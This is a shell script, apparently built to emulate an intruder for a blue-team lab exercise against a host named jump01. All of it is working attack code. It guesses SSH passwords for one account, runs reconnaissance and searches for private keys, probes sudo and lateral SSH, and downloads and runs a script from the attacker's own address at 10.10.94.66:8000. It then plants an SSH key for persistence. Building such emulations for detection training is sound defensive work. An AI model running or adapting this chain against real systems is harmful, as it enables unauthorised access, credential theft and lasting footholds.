#!/bin/sh
# The visitor's four minutes on jump01, for blue.sh night.
# LAB ONLY. It guesses seven published passwords for one account in
# your own lab, looks around, and leaves a key. Nothing here works
# against anything but this lab, and nothing is destroyed.
H=jump01
O="-o StrictHostKeyChecking=accept-new -o LogLevel=ERROR"
say() { printf '#!/bin/sh\necho "%s"\n' "$1" > /tmp/say; chmod +x /tmp/say; }
login() {       # login PASSWORD [COMMAND]
  say "$1"; shift
  SSH_ASKPASS=/tmp/say SSH_ASKPASS_REQUIRE=force setsid -w ssh $O \
    -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
    tidewell@$H "$@" < /dev/null
}
cd /tmp && rm -f vk vk.pub
(cd /night && exec python3 -m http.server 8000 > /dev/null 2>&1) &
ssh-keygen -q -t ed25519 -N "" -C visitor -f vk < /dev/null

# 1. Guesses around a pattern: the company's name and a year.
for p in Tidewell2023 tidewell-2023 Tidewell-2021 Tidewell-2022 \
         Tidewell-2024 Tidewell2024!; do
  login "$p" true 2> /dev/null; sleep 2
done
P=Tidewell-2023
# 2. In. Who am I, what is here, where can I go?
login $P 'id; uname -a; getent passwd; cat /etc/hosts'; sleep 4
login $P 'ls -la /opt /opt/copyjob; grep -rls "PRIVATE KEY" /opt \
  /home /srv 2> /dev/null'; sleep 4
login $P "echo $P | sudo -S -l" 2> /dev/null; sleep 3
login $P 'ssh -o BatchMode=yes -o StrictHostKeyChecking=no \
  -o LogLevel=ERROR svc-copy@file01 true'; sleep 3
# 3. A small tool, fetched from the visitor's own address.
login $P 'mkdir -p /tmp/.x && curl -s -o /tmp/.x/look.sh \
  http://10.10.94.66:8000/look.sh && sh /tmp/.x/look.sh > /tmp/.x/out.txt;
  cat /tmp/.x/out.txt'; sleep 4
# 4. A key of its own, so that the password is no longer needed.
login $P "echo '$(cat vk.pub)' >> .ssh/authorized_keys"; sleep 3
# 5. Back in with the key. This session stays open.
setsid ssh $O -i vk tidewell@$H 'sleep 3000' < /dev/null > /dev/null 2>&1 &
sleep 2
